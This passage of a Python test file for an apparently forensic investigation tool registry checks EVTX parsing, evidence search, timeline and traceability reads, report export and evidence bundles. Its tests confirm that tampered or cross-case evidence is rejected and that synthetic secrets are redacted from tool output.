    case_id = "CASE-20260727-RUNTIME-EVTX-REJECT"
    other_case_id = "CASE-20260727-RUNTIME-EVTX-OTHER"
    runtime = RuntimePaths.from_home(tmp_path)
    for target in (case_id, other_case_id):
        run_agent_tool(
            runtime,
            target,
            "scenario_load",
            {"scenario_id": "multi-hop-trace-001"},
        )
    source = tmp_path / "runtime-reject.evtx"
    source.write_bytes(b"ElfFile\x00TraceUSB Runtime EVTX Reject")
    current = import_evidence_path(
        runtime,
        case_id,
        source,
        "windows_event_log",
    )
    other_source = tmp_path / "runtime-reject-other.evtx"
    other_source.write_bytes(b"ElfFile\x00TraceUSB Runtime EVTX Other Case")
    import_evidence_path(
        runtime,
        other_case_id,
        other_source,
        "windows_event_log",
    )
    wrong_source = tmp_path / "wrong-source.evtx"
    wrong_source.write_bytes(b"ElfFile\x00Wrong source")
    wrong = import_evidence_path(
        runtime,
        case_id,
        wrong_source,
        "customer_note",
    )
    other_unique_source = tmp_path / "runtime-reject-other-unique.evtx"
    other_unique_source.write_bytes(b"ElfFile\x00TraceUSB Runtime EVTX Unique Other")
    import_evidence_path(
        runtime,
        other_case_id,
        other_unique_source,
        "windows_event_log",
    )
    other_cross_case_source = tmp_path / "runtime-reject-other-cross.evtx"
    other_cross_case_source.write_bytes(b"ElfFile\x00TraceUSB Runtime EVTX Cross Only")
    other = import_evidence_path(
        runtime,
        other_case_id,
        other_cross_case_source,
        "windows_event_log",
    )
    converter_calls: list[str] = []

    def forbidden_converter(*_args, **_kwargs):
        converter_calls.append("called")
        raise AssertionError("invalid EVTX authority must fail before process creation")

    registry = InvestigationToolRegistry(
        runtime,
        evtx_converter_runner=forbidden_converter,
    )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "windows_evtx_parse",
            "1.0.0",
            {"evidence_id": current.evidence_id, "max_events": 0},
        )
    with pytest.raises(ToolInputInvalid):
        registry.validate(
            "windows_evtx_parse",
            "1.0.0",
            {
                "evidence_id": current.evidence_id,
                "max_events": 5,
                "command_text": "Get-WinEvent",
            },
        )

    cross_case = registry.execute(
        "windows_evtx_parse",
        "1.0.0",
        case_id,
        registry.validate(
            "windows_evtx_parse",
            "1.0.0",
            {"evidence_id": other.evidence_id},
        ),
    )
    assert cross_case.status.value == "failed"
    assert cross_case.error_code == "windows_evtx_evidence_invalid"

    wrong_type = registry.execute(
        "windows_evtx_parse",
        "1.0.0",
        case_id,
        registry.validate(
            "windows_evtx_parse",
            "1.0.0",
            {"evidence_id": wrong.evidence_id},
        ),
    )
    assert wrong_type.status.value == "failed"
    assert wrong_type.error_code == "windows_evtx_source_type_invalid"

    Path(current.stored_abs_path).write_bytes(b"tampered")
    tampered = registry.execute(
        "windows_evtx_parse",
        "1.0.0",
        case_id,
        registry.validate(
            "windows_evtx_parse",
            "1.0.0",
            {"evidence_id": current.evidence_id},
        ),
    )
    assert tampered.status.value == "failed"
    assert tampered.error_code == "windows_evtx_evidence_invalid"
    assert converter_calls == []


def test_windows_evtx_parse_conversion_failure_is_bounded_and_writes_nothing(
    tmp_path: Path,
):
    case_id = "CASE-20260727-RUNTIME-EVTX-FAIL"
    runtime = RuntimePaths.from_home(tmp_path)
    run_agent_tool(
        runtime,
        case_id,
        "scenario_load",
        {"scenario_id": "multi-hop-trace-001"},
    )
    source = tmp_path / "runtime-fail.evtx"
    source.write_bytes(b"ElfFile\x00TraceUSB Runtime EVTX Failure")
    evidence = import_evidence_path(
        runtime,
        case_id,
        source,
        "windows_event_log",
    )
    before_audits = list_audit_events(runtime, case_id)
    registry = InvestigationToolRegistry(
        runtime,
        evtx_converter_runner=lambda *_args: EvtxConversionResult(
            status="conversion_failed",
            rows=[],
            stderr="synthetic raw converter detail",
            exit_code=13,
        ),
    )

    outcome = registry.execute(
        "windows_evtx_parse",
        "1.0.0",
        case_id,
        registry.validate(
            "windows_evtx_parse",
            "1.0.0",
            {"evidence_id": evidence.evidence_id, "max_events": 10},
        ),
    )

    assert outcome.status.value == "failed"
    assert outcome.error_code == "windows_evtx_conversion_failed"
    assert outcome.artifact_refs == []
    assert outcome.audit_refs == []
    assert outcome.evidence_refs == [evidence.evidence_id]
    assert outcome.side_effects.model_dump() == {
        "writes_case_db": False,
        "writes_files": False,
        "writes_audit": False,
        "calls_llm": False,
        "executes_command": True,
    }
    assert "synthetic raw converter detail" not in json.dumps(outcome.details)
    assert list_audit_events(runtime, case_id) == before_audits
    assert not (runtime.case_dir(case_id) / "derived" / "events").exists()


def test_windows_event_analyze_rejects_wrong_source_native_evtx_cross_case_and_tamper(
    tmp_path: Path,
    monkeypatch,
):
    case_id = "CASE-20260726-WINDOWS-EVENT-REJECT"
    other_case_id = "CASE-20260726-WINDOWS-EVENT-OTHER"
    runtime = RuntimePaths.from_home(tmp_path)
    for target in (case_id, other_case_id):
        run_agent_tool(
            runtime,
            target,
            "scenario_load",
            {"scenario_id": "multi-hop-trace-001"},
        )
    event_source = (
        Path(__file__).resolve().parents[2]
        / "samples"
        / "scenarios"
        / "multi-hop-trace-001"
        / "14_windows_security_events.json"
    )
    import_evidence_path(
        runtime,
        case_id,
        event_source,
        "windows_event_log",
    )
    import_evidence_path(
        runtime,
        other_case_id,
        event_source,
        "windows_event_log",
    )
    registry = InvestigationToolRegistry(runtime)
    current_items = list_evidence(runtime, case_id)
    event_item = next(
        item for item in current_items if item["source_type"] == "windows_event_log"
    )
    wrong_source = next(
        item for item in current_items if item["source_type"] == "firewall_log"
    )

    wrong = registry.execute(
        "windows_event_analyze",
        "1.0.0",
        case_id,
        registry.validate(
            "windows_event_analyze",
            "1.0.0",
            {"evidence_ids": [wrong_source["evidence_id"]]},
        ),
    )
    assert wrong.status.value == "failed"
    assert wrong.error_code == "windows_event_source_type_invalid"

    other_source = tmp_path / "other-events.json"
    other_source.write_text(
        '[{"TimeCreated":"2026-07-26T00:00:00Z","Id":4625}]',
        encoding="utf-8",
    )
    other_evidence = import_evidence_path(
        runtime,
        other_case_id,
        other_source,
        "windows_event_log",
    )
    cross_case = registry.execute(
        "windows_event_analyze",
        "1.0.0",
        case_id,
        registry.validate(
            "windows_event_analyze",
            "1.0.0",
            {"evidence_ids": [other_evidence.evidence_id]},
        ),
    )
    assert cross_case.status.value == "failed"
    assert cross_case.error_code == "windows_event_evidence_invalid"

    evtx_source = runtime.case_dir(case_id) / "imports" / "native.evtx"
    evtx_source.parent.mkdir(parents=True, exist_ok=True)
    evtx_source.write_bytes(b"ElfFile\x00TraceUSB")
    evtx_evidence = import_evidence_path(
        runtime,
        case_id,
        evtx_source,
        "windows_event_log",
    )

    def fail_if_called(*_args, **_kwargs):
        raise AssertionError("native EVTX must be rejected before scoped parser")

    monkeypatch.setattr(
        "app.services.investigation_tools.analyze_windows_events_scoped",
        fail_if_called,
    )
    native = registry.execute(
        "windows_event_analyze",
        "1.0.0",
        case_id,
        registry.validate(
            "windows_event_analyze",
            "1.0.0",
            {"evidence_ids": [evtx_evidence.evidence_id]},
        ),
    )
    assert native.status.value == "failed"
    assert native.error_code == "windows_event_native_evtx_unsupported"
    assert native.details["native_evtx_not_consumed"] is True
    assert native.details["commands_not_executed"] is True

    Path(event_item["stored_abs_path"]).write_text("tampered", encoding="utf-8")
    tampered = registry.execute(
        "windows_event_analyze",
        "1.0.0",
        case_id,
        registry.validate(
            "windows_event_analyze",
            "1.0.0",
            {"evidence_ids": [event_item["evidence_id"]]},
        ),
    )
    assert tampered.status.value == "failed"
    assert tampered.error_code == "windows_event_evidence_invalid"


def test_windows_command_short_preview_keeps_customer_content(
    case_runtime: RuntimePaths,
    monkeypatch: pytest.MonkeyPatch,
):
    stdout = b"customer=ACME incident=IR-2026-07\n"
    stderr = b"customer warning remains visible\n"

    outcome, _, _ = _execute_stubbed_command(
        case_runtime,
        monkeypatch,
        stdout=stdout,
        stderr=stderr,
    )

    assert outcome.details["stdout_preview"] == {
        "byte_count": len(stdout),
        "encoding": "utf-8-errors-replace",
        "truncated": False,
        "head": stdout.decode("utf-8"),
        "tail": "",
    }
    assert outcome.details["stderr_preview"]["head"] == stderr.decode("utf-8")


def test_windows_command_long_preview_has_bounded_head_and_tail(
    case_runtime: RuntimePaths,
    monkeypatch: pytest.MonkeyPatch,
):
    stdout = (b"H" * 1_100) + (b"middle" * 800) + (b"T" * 1_100)

    outcome, _, _ = _execute_stubbed_command(
        case_runtime,
        monkeypatch,
        stdout=stdout,
    )

    preview = outcome.details["stdout_preview"]
    assert preview["byte_count"] == len(stdout)
    assert preview["truncated"] is True
    assert preview["head"] == "H" * 1_000
    assert preview["tail"] == "T" * 1_000
    assert len(preview["head"]) <= 1_000
    assert len(preview["tail"]) <= 1_000


def test_windows_command_preview_replaces_invalid_utf8(
    case_runtime: RuntimePaths,
    monkeypatch: pytest.MonkeyPatch,
):
    stdout = b"prefix-\xff-suffix"

    outcome, _, _ = _execute_stubbed_command(
        case_runtime,
        monkeypatch,
        stdout=stdout,
    )

    preview = outcome.details["stdout_preview"]
    assert preview["encoding"] == "utf-8-errors-replace"
    assert preview["head"] == "prefix-\ufffd-suffix"


def test_windows_command_preview_removes_only_system_secrets_and_keeps_raw_bytes(
    case_runtime: RuntimePaths,
    monkeypatch: pytest.MonkeyPatch,
):
    secret = "minimax-system-secret"
    capability = "case-bound-capability-secret"
    monkeypatch.setenv("MiniMax_API_KEY", secret)
    stdout = (
        "customer=ACME password=customer-owned\n"
        f"MiniMax_API_KEY={secret}\n"
        f"TRACEUSB_MCP_CAPABILITY={capability}\n"
        f"standalone={secret}\n"
    ).encode("utf-8")

    outcome, stdout_path, _ = _execute_stubbed_command(
        case_runtime,
        monkeypatch,
        stdout=stdout,
    )

    preview_text = (
        outcome.details["stdout_preview"]["head"]
        + outcome.details["stdout_preview"]["tail"]
    )
    assert "customer=ACME password=customer-owned" in preview_text
    assert "MiniMax_API_KEY" not in preview_text
    assert secret not in preview_text
    assert "TRACEUSB_MCP_CAPABILITY" not in preview_text
    assert capability not in preview_text
    assert stdout_path.read_bytes() == stdout


def test_registry_rejects_unknown_tool_and_version(case_runtime: RuntimePaths):
    registry = InvestigationToolRegistry(case_runtime)

    with pytest.raises(ToolNotFound):
        registry.validate("scenario_load", "1.0.0", {})
    with pytest.raises(ToolNotFound):
        registry.validate("case_status_read", "2.0.0", {})


def test_registry_adapts_existing_service_result_to_tool_outcome(case_runtime: RuntimePaths):
    registry = InvestigationToolRegistry(case_runtime)
    arguments = registry.validate(
        "evidence_search",
        "1.0.0",
        {"query": "203.0.113.23", "limit": 8},
    )

    outcome = registry.execute("evidence_search", "1.0.0", CASE_ID, arguments)

    assert outcome.status == "completed"
    assert outcome.side_effects.writes_case_db is False
    assert outcome.side_effects.executes_command is False
    assert outcome.evidence_refs
    assert all(value.startswith("EV-") for value in outcome.evidence_refs)
    assert outcome.details["content_type"] == "evidence_search_results"
    assert outcome.details["search_scope"] == "current_case"
    assert outcome.details["total_matched_evidence"] >= 1
    assert outcome.details["returned_result_count"] == len(outcome.details["results"])
    assert outcome.details["results"][0]["evidence_id"].startswith("EV-")
    assert "stored_abs_path" not in outcome.details["results"][0]


def test_evidence_search_model_details_are_bounded_lineage_aware_and_secret_safe(
    case_runtime: RuntimePaths,
    monkeypatch: pytest.MonkeyPatch,
):
    from app.services import investigation_tools

    secret = "runtime-search-secret-value"
    monkeypatch.setenv("MiniMax_API_KEY", secret)
    results = [
        {
            "evidence_id": f"EV-SEARCH-{index:04d}",
            "source_type": "command_output" if index == 0 else "firewall_log",
            "original_filename": f"evidence-{index}.txt",
            "stored_abs_path": f"C:/must-not-leak/{index}.txt",
            "stored_rel_path": f"cases/{CASE_ID}/evidence/raw/{index}.txt",
            "sha256": f"{index:064x}"[-64:],
            "related_task_id": f"TASK-{index}" if index == 1 else None,
            "related_command_id": "CMD-SEARCH-0001" if index == 0 else None,
            "matched_fields": ["raw_content"],
            "snippets": [
                {"source": "raw_content", "line": 1, "text": secret + ("x" * 900)},
                {"source": "raw_content", "line": 2, "text": "second"},
                {"source": "raw_content", "line": 3, "text": "must be omitted"},
            ],
            "scanned": True,
            "skipped_reason": None,
        }
        for index in range(20)
    ]
    monkeypatch.setattr(
        investigation_tools,
        "search_evidence",
        lambda *_args, **_kwargs: {
            "case_id": CASE_ID,
            "query": "needle",
            "source_type": None,
            "limit": 50,
            "total_matched_evidence": 20,
            "truncated": False,
            "results": results,
            "scan_summary": {"evidence_skipped": 0},
        },
    )
    registry = InvestigationToolRegistry(case_runtime)

    outcome = registry.execute(
        "evidence_search",
        "1.0.0",
        CASE_ID,
        registry.validate("evidence_search", "1.0.0", {"query": "needle", "limit": 50}),
    )

    details = outcome.details
    assert details["returned_result_count"] == 8
    assert details["model_results_truncated"] is True
    assert details["results"][0]["related_command_id"] == "CMD-SEARCH-0001"
    assert details["results"][1]["related_task_id"] == "TASK-1"
    assert len(details["results"][0]["snippets"]) == 2
    assert len(details["results"][0]["snippets"][0]["text"]) <= 500
    serialized = json.dumps(details, ensure_ascii=False)
    assert secret not in serialized
    assert "must-not-leak" not in serialized
    assert "stored_abs_path" not in serialized


def test_evidence_search_zero_matches_is_completed_explicit_empty_result(
    case_runtime: RuntimePaths,
    monkeypatch: pytest.MonkeyPatch,
):
    from app.services import investigation_tools

    monkeypatch.setattr(
        investigation_tools,
        "search_evidence",
        lambda *_args, **_kwargs: {
            "case_id": CASE_ID,
            "query": "not-present",
            "source_type": None,
            "limit": 10,
            "total_matched_evidence": 0,
            "truncated": False,
            "results": [],
            "scan_summary": {"evidence_skipped": 0},
        },
    )
    registry = InvestigationToolRegistry(case_runtime)

    outcome = registry.execute(
        "evidence_search",
        "1.0.0",
        CASE_ID,
        registry.validate("evidence_search", "1.0.0", {"query": "not-present"}),
    )

    assert outcome.status == "completed"
    assert outcome.details["total_matched_evidence"] == 0
    assert outcome.details["returned_result_count"] == 0
    assert outcome.details["results"] == []
    assert outcome.evidence_refs == []


def test_notebook_summary_model_details_are_explicitly_advisory_and_bounded(
    case_runtime: RuntimePaths,
):
    registry = InvestigationToolRegistry(case_runtime)

    outcome = registry.execute(
        "notebook_summary",
        "1.0.0",
        CASE_ID,
        registry.validate("notebook_summary", "1.0.0", {}),
    )

    details = outcome.details
    assert details["content_type"] == "advisory_investigation_summary"
    assert details["advisory_only"] is True
    assert details["confirmed_fact"] is False
    assert isinstance(details["investigation_state"], dict)
    assert isinstance(details["summary_counts"], dict)
    assert len(details["blockers"]) <= 5
    assert len(details["recommended_next_actions"]) <= 5
    assert len(details["required_inputs"]) <= 5
    assert len(details["recent_evidence"]) <= 5
    assert len(details["recent_commands"]) <= 5
    assert details["delivery_readiness"]["schema_version"] == (
        "traceusb.case_dossier.delivery_readiness.v2"
    )
    assert details["delivery_readiness"]["status"] in {
        "ready",
        "review_required",
        "unavailable",
    }
    assert details["delivery_readiness"]["advisory"] is True
    assert details["delivery_readiness"]["confirmed_fact"] is False


def test_registry_write_tools_return_portable_artifacts(case_runtime: RuntimePaths):
    registry = InvestigationToolRegistry(case_runtime)

    review = registry.execute(
        "investigation_review_generate",
        "1.0.0",
        CASE_ID,
        registry.validate("investigation_review_generate", "1.0.0", {}),
    )
    report = registry.execute(
        "final_report_draft_generate",
        "1.0.0",
        CASE_ID,
        registry.validate("final_report_draft_generate", "1.0.0", {"variant": "brief"}),
    )

    assert review.artifact_refs and report.artifact_refs
    assert all(item.rel_path.startswith(f"cases/{CASE_ID}/") for item in [*review.artifact_refs, *report.artifact_refs])
    assert review.side_effects.writes_files is True
    assert review.side_effects.writes_audit is True
    assert report.side_effects.executes_command is False


def test_timeline_read_is_evidence_gated_windowed_bounded_and_read_only(
    case_runtime: RuntimePaths,
):
    registry = InvestigationToolRegistry(case_runtime)
    evidence_items = list_evidence(case_runtime, CASE_ID)[:2]
    evidence_ids = [item["evidence_id"] for item in evidence_items]
    graph_before = deepcopy(read_graph(case_runtime, CASE_ID))
    tasks_before = deepcopy(list_tasks(case_runtime, CASE_ID))
    commands_before = deepcopy(list_commands(case_runtime, CASE_ID))
    evidence_before = deepcopy(list_evidence(case_runtime, CASE_ID))
    audits_before = deepcopy(list_audit_events(case_runtime, CASE_ID))

    outcome = registry.execute(
        "timeline_read",
        "1.0.0",
        CASE_ID,
        registry.validate(
            "timeline_read",
            "1.0.0",
            {
                "evidence_ids": evidence_ids,
                "source_types": ["evidence"],
                "order": "desc",
                "limit": 1,
            },
        ),
        runtime_tool_call_id="AGTC-TIMELINE-READ-0001",
    )

    assert outcome.status.value == "completed"
    assert outcome.evidence_refs == sorted(evidence_ids)
    assert outcome.artifact_refs == []
    assert outcome.audit_refs == []
    assert outcome.side_effects.model_dump() == {
        "writes_case_db": False,
        "writes_files": False,
        "writes_audit": False,
        "calls_llm": False,
        "executes_command": False,
    }
    details = outcome.details
    assert details["content_type"] == "evidence_timeline"
    assert details["schema_version"] == "traceusb.evidence_timeline.v1"
    assert details["requested_evidence_ids"] == sorted(evidence_ids)
    assert details["source_types"] == ["evidence"]
    assert details["order"] == "desc"
    assert details["matched_event_count"] == 2
    assert details["returned_event_count"] == 1
    assert details["truncated"] is True
    assert details["confirmed_fact"] is False
    assert details["events"][0]["evidence_refs"] in (
        [evidence_ids[0]],
        [evidence_ids[1]],
    )
    serialized = json.dumps(details, ensure_ascii=False)
    assert str(case_runtime.traceusb_home) not in serialized
    assert "abs_path" not in serialized
    assert "stored_abs_path" not in serialized

    selected = details["events"][0]
    inclusive = registry.execute(
        "timeline_read",
        "1.0.0",
        CASE_ID,
        registry.validate(
            "timeline_read",
            "1.0.0",
            {
                "evidence_ids": evidence_ids,
                "source_types": ["evidence"],
                "start_time": selected["ts"],
                "end_time": selected["ts"],
                "order": "asc",
                "limit": 10,
            },
        ),
    )
    assert inclusive.status.value == "completed"
    assert inclusive.details["matched_event_count"] == 1
    assert inclusive.details["events"][0]["ts"] == selected["ts"]
    assert inclusive.details["coverage"]["zero_event_scope_only"] is True

    assert read_graph(case_runtime, CASE_ID) == graph_before
    assert list_tasks(case_runtime, CASE_ID) == tasks_before
    assert list_commands(case_runtime, CASE_ID) == commands_before
    assert list_evidence(case_runtime, CASE_ID) == evidence_before
    assert list_audit_events(case_runtime, CASE_ID) == audits_before


def test_timeline_read_zero_event_is_coverage_bounded_and_tamper_fails(
    case_runtime: RuntimePaths,
):
    registry = InvestigationToolRegistry(case_runtime)
    evidence_item = list_evidence(case_runtime, CASE_ID)[0]
    evidence_id = evidence_item["evidence_id"]
    other_case_id = "CASE-20260727-TIMELINE-OTHER"
    run_agent_tool(
        case_runtime,
        other_case_id,
        "scenario_load",
        {"scenario_id": "multi-hop-trace-002"},
    )
    cross_case_evidence_id = list_evidence(case_runtime, other_case_id)[0][
        "evidence_id"
    ]

    for rejected_evidence_id in (
        "EV-DOES-NOT-EXIST",
        cross_case_evidence_id,
    ):
        rejected = registry.execute(
            "timeline_read",
            "1.0.0",
            CASE_ID,
            registry.validate(
                "timeline_read",
                "1.0.0",
                {"evidence_ids": [rejected_evidence_id]},
            ),
        )
        assert rejected.status.value == "failed"
        assert rejected.error_code == "timeline_evidence_invalid"

    zero = registry.execute(
        "timeline_read",
        "1.0.0",
        CASE_ID,
        registry.validate(
            "timeline_read",
            "1.0.0",
            {
                "evidence_ids": [evidence_id],
                "source_types": ["windows_event"],
                "limit": 10,
            },
        ),
    )
    assert zero.status.value == "completed"
    assert zero.details["matched_event_count"] == 0
    assert zero.details["returned_event_count"] == 0
    assert zero.details["events"] == []
    assert zero.details["coverage"]["negative_observation"] is True
    assert zero.details["coverage"]["absence_not_proven"] is True
    assert zero.details["no_event_evidence_ids"] == [evidence_id]

    Path(evidence_item["stored_abs_path"]).write_bytes(b"tampered timeline evidence")
    tampered = registry.execute(
        "timeline_read",
        "1.0.0",
        CASE_ID,
        registry.validate(
            "timeline_read",
            "1.0.0",
            {"evidence_ids": [evidence_id]},
        ),
    )
    assert tampered.status.value == "failed"
    assert tampered.error_code == "timeline_evidence_invalid"
    assert tampered.details["confirmed_fact"] is False


def test_timeline_read_projection_redacts_runtime_secret_and_drops_raw_fields(
    case_runtime: RuntimePaths,
    monkeypatch: pytest.MonkeyPatch,
):
    from app.services import runtime_timeline

    evidence_id = list_evidence(case_runtime, CASE_ID)[0]["evidence_id"]
    secret = "timeline-secret-must-not-leak"
    monkeypatch.setattr(
        runtime_timeline,
        "build_case_timeline",
        lambda *_args, **_kwargs: {
            "events": [
                {
                    "ts": "2026-07-27T00:00:00+00:00",
                    "kind": "windows_event",
                    "ref_id": "EVT-SECRET",
                    "title": f"synthetic {secret}",
                    "summary": f"synthetic {secret}",
                    "evidence_ids": [evidence_id],
                    "source_type": "windows_event",
                    "rel_path": (
                        f"cases/{CASE_ID}/evidence/derived/synthetic.json"
                    ),
                    "abs_path": "C:/must-not-leak/synthetic.json",
                    "raw_message": f"raw {secret}",
                    "sort_index": 0,
                }
            ]
        },
    )
    registry = InvestigationToolRegistry(case_runtime)

    outcome = registry.execute(
        "timeline_read",
        "1.0.0",
        CASE_ID,
        registry.validate(
            "timeline_read",
            "1.0.0",
            {
                "evidence_ids": [evidence_id],
                "source_types": ["windows_event"],
            },
        ),
        runtime_secret_values=(secret,),
    )

    assert outcome.status.value == "completed"
    serialized = json.dumps(outcome.details, ensure_ascii=False)
    assert secret not in serialized
    assert "C:/must-not-leak" not in serialized
    assert "raw_message" not in serialized
    assert "[secret]" in serialized


def test_traceability_read_is_evidence_gated_bounded_and_read_only(
    case_runtime: RuntimePaths,
):
    registry = InvestigationToolRegistry(case_runtime)
    evidence_items = list_evidence(case_runtime, CASE_ID)[:2]
    evidence_ids = [item["evidence_id"] for item in evidence_items]
    graph_before = deepcopy(read_graph(case_runtime, CASE_ID))
    tasks_before = deepcopy(list_tasks(case_runtime, CASE_ID))
    commands_before = deepcopy(list_commands(case_runtime, CASE_ID))
    evidence_before = deepcopy(list_evidence(case_runtime, CASE_ID))
    audits_before = deepcopy(list_audit_events(case_runtime, CASE_ID))

    outcome = registry.execute(
        "traceability_read",
        "1.0.0",
        CASE_ID,
        registry.validate(
            "traceability_read",
            "1.0.0",
            {
                "evidence_ids": evidence_ids,
                "limit_per_relation": 1,
            },
        ),
        runtime_tool_call_id="AGTC-TRACEABILITY-READ-0001",
    )

    assert outcome.status.value == "completed"
    assert outcome.evidence_refs == sorted(evidence_ids)
    assert outcome.artifact_refs == []
    assert outcome.audit_refs == []
    assert outcome.side_effects.model_dump() == {
        "writes_case_db": False,
        "writes_files": False,
        "writes_audit": False,
        "calls_llm": False,
        "executes_command": False,
    }
    details = outcome.details
    assert details["content_type"] == "evidence_traceability"
    assert details["schema_version"] == "traceusb.evidence_traceability.v1"
    assert details["requested_evidence_ids"] == sorted(evidence_ids)
    assert details["returned_evidence_ids"] == sorted(evidence_ids)
    assert details["limit_per_relation"] == 1
    assert details["confirmed_fact"] is False
    assert all(
        count["returned"] <= 1
        for anchor in details["anchors"]
        for count in anchor["relation_counts"].values()
    )
    serialized = json.dumps(details, ensure_ascii=False)
    for forbidden in (
        str(case_runtime.traceusb_home),
        "stored_abs_path",
        "command_text",
        "prompt_context_id",
        "stdout_abs_path",
        "stderr_abs_path",
        '"details"',
        '"properties"',
        "confirmed_facts",
        "hypotheses",
    ):
        assert forbidden not in serialized

    assert read_graph(case_runtime, CASE_ID) == graph_before
    assert list_tasks(case_runtime, CASE_ID) == tasks_before
    assert list_commands(case_runtime, CASE_ID) == commands_before
    assert list_evidence(case_runtime, CASE_ID) == evidence_before
    assert list_audit_events(case_runtime, CASE_ID) == audits_before


def test_traceability_read_missing_cross_case_and_tampered_evidence_fail_closed(
    case_runtime: RuntimePaths,
):
    registry = InvestigationToolRegistry(case_runtime)
    evidence_item = list_evidence(case_runtime, CASE_ID)[0]
    evidence_id = evidence_item["evidence_id"]
    other_case_id = "CASE-20260727-TRACEABILITY-OTHER"
    run_agent_tool(
        case_runtime,
        other_case_id,
        "scenario_load",
        {"scenario_id": "multi-hop-trace-002"},
    )
    cross_case_evidence_id = list_evidence(case_runtime, other_case_id)[0][
        "evidence_id"
    ]

    for rejected_evidence_id in (
        "EV-DOES-NOT-EXIST",
        cross_case_evidence_id,
    ):
        rejected = registry.execute(
            "traceability_read",
            "1.0.0",
            CASE_ID,
            registry.validate(
                "traceability_read",
                "1.0.0",
                {"evidence_ids": [rejected_evidence_id]},
            ),
        )
        assert rejected.status.value == "failed"
        assert rejected.error_code == "traceability_evidence_invalid"

    Path(evidence_item["stored_abs_path"]).write_bytes(
        b"tampered traceability evidence"
    )
    tampered = registry.execute(
        "traceability_read",
        "1.0.0",
        CASE_ID,
        registry.validate(
            "traceability_read",
            "1.0.0",
            {"evidence_ids": [evidence_id]},
        ),
    )
    assert tampered.status.value == "failed"
    assert tampered.error_code == "traceability_evidence_invalid"
    assert tampered.details["confirmed_fact"] is False


@pytest.mark.parametrize(
    ("report_format", "variant", "magic", "artifact_kind", "audit_action"),
    [
        (
            "docx",
            "full",
            b"PK",
            "final_report_docx",
            "report.final_draft_docx.saved",
        ),
        (
            "pdf",
            "brief",
            b"%PDF",
            "final_report_pdf",
            "report.final_draft_pdf.saved",
        ),
    ],
)
def test_registry_final_report_export_returns_exact_portable_artifact_authority(
    case_runtime: RuntimePaths,
    report_format: str,
    variant: str,
    magic: bytes,
    artifact_kind: str,
    audit_action: str,
):
    registry = InvestigationToolRegistry(case_runtime)
    graph_before = read_graph(case_runtime, CASE_ID)
    tasks_before = list_tasks(case_runtime, CASE_ID)
    commands_before = list_commands(case_runtime, CASE_ID)
    evidence_before = list_evidence(case_runtime, CASE_ID)
    audits_before = list_audit_events(case_runtime, CASE_ID)

    outcome = registry.execute(
        "final_report_export",
        "1.0.0",
        CASE_ID,
        registry.validate(
            "final_report_export",
            "1.0.0",
            {"variant": variant, "format": report_format},
        ),
    )

    assert outcome.status.value == "completed"
    assert outcome.details == {
        "content_type": "final_report_export",
        "schema_version": "traceusb.final_report.v2",
        "report_id": outcome.details["report_id"],
        "variant": variant,
        "format": report_format,
        "size": outcome.details["size"],
        "draft": True,
        "confirmed_fact": False,
    }
    assert outcome.details["report_id"].startswith("RPT-")
    assert outcome.details["size"] > 0
    assert outcome.evidence_refs == []
    assert len(outcome.artifact_refs) == 1
    assert len(outcome.audit_refs) == 1
    artifact = outcome.artifact_refs[0]
    assert artifact.kind == artifact_kind
    assert artifact.rel_path.startswith(
        f"cases/{CASE_ID}/reports/final-drafts/"
    )
    path = case_runtime.abs_from_rel(artifact.rel_path)
    content = path.read_bytes()
    assert content.startswith(magic)
    assert len(content) == outcome.details["size"]
    assert sha256(content).hexdigest() == artifact.sha256
    assert outcome.side_effects.writes_files is True
    assert outcome.side_effects.writes_audit is True
    assert outcome.side_effects.executes_command is False
    assert read_graph(case_runtime, CASE_ID) == graph_before
    assert list_tasks(case_runtime, CASE_ID) == tasks_before
    assert list_commands(case_runtime, CASE_ID) == commands_before
    assert list_evidence(case_runtime, CASE_ID) == evidence_before
    audits_after = list_audit_events(case_runtime, CASE_ID)
    assert len(audits_after) == len(audits_before) + 1
    assert audits_after[-1]["action_type"] == audit_action
    assert audits_after[-1]["audit_id"] == outcome.audit_refs[0]


def test_registry_case_evidence_bundle_generate_returns_exact_bounded_authority(
    case_runtime: RuntimePaths,
):
    registry = InvestigationToolRegistry(case_runtime)
    graph_before = deepcopy(read_graph(case_runtime, CASE_ID))
    tasks_before = deepcopy(list_tasks(case_runtime, CASE_ID))
    commands_before = deepcopy(list_commands(case_runtime, CASE_ID))
    evidence_before = deepcopy(list_evidence(case_runtime, CASE_ID))
    audits_before = list_audit_events(case_runtime, CASE_ID)

    outcome = registry.execute(
        "case_evidence_bundle_generate",
        "1.0.0",
        CASE_ID,
        registry.validate("case_evidence_bundle_generate", "1.0.0", {}),
    )

    assert outcome.status.value == "completed"
    assert outcome.details == {
        "content_type": "case_evidence_bundle",
        "schema_version": "traceusb.case_evidence_bundle.v1",
        "bundle_id": outcome.details["bundle_id"],
        "included_file_count": outcome.details["included_file_count"],
        "manifest_only_count": outcome.details["manifest_only_count"],
        "evidence_manifest_summary": {
            "total_count": outcome.details["manifest_only_count"],
            "raw_evidence_manifest_only": True,
        },
        "snapshot_semantics": "new_bundle_per_new_tool_call",
        "confirmed_fact": False,
    }
    assert outcome.details["bundle_id"].startswith("BUNDLE-")
    assert outcome.details["included_file_count"] >= 0
    assert outcome.details["manifest_only_count"] == len(evidence_before)
    assert outcome.evidence_refs == []
    assert [item.kind for item in outcome.artifact_refs] == [
        "case_evidence_bundle_manifest_json",
        "case_evidence_bundle_manifest_md",
        "case_evidence_bundle_zip",
    ]
    assert all(
        item.rel_path.startswith(f"cases/{CASE_ID}/exports/bundles/")
        and len(item.sha256) == 64
        and case_runtime.abs_from_rel(item.rel_path).is_file()
        and sha256(case_runtime.abs_from_rel(item.rel_path).read_bytes()).hexdigest()
        == item.sha256
        for item in outcome.artifact_refs
    )
    assert len(outcome.audit_refs) == 1
    assert outcome.side_effects.writes_files is True
    assert outcome.side_effects.writes_audit is True
    assert outcome.side_effects.writes_case_db is False
    assert outcome.side_effects.executes_command is False
    serialized = outcome.model_dump_json()
    assert str(case_runtime.traceusb_home) not in serialized
    assert "source_abs_path" not in serialized
    assert '"items"' not in serialized
    assert read_graph(case_runtime, CASE_ID) == graph_before
    assert list_tasks(case_runtime, CASE_ID) == tasks_before
    assert list_commands(case_runtime, CASE_ID) == commands_before
    assert list_evidence(case_runtime, CASE_ID) == evidence_before
    audits_after = list_audit_events(case_runtime, CASE_ID)
    assert len(audits_after) == len(audits_before) + 1
    assert audits_after[-1]["action_type"] == "export.bundle.saved"
    assert audits_after[-1]["audit_id"] == outcome.audit_refs[0]


def test_registry_case_evidence_bundle_generate_supports_long_artifact_revalidation(
    tmp_path: Path,
):
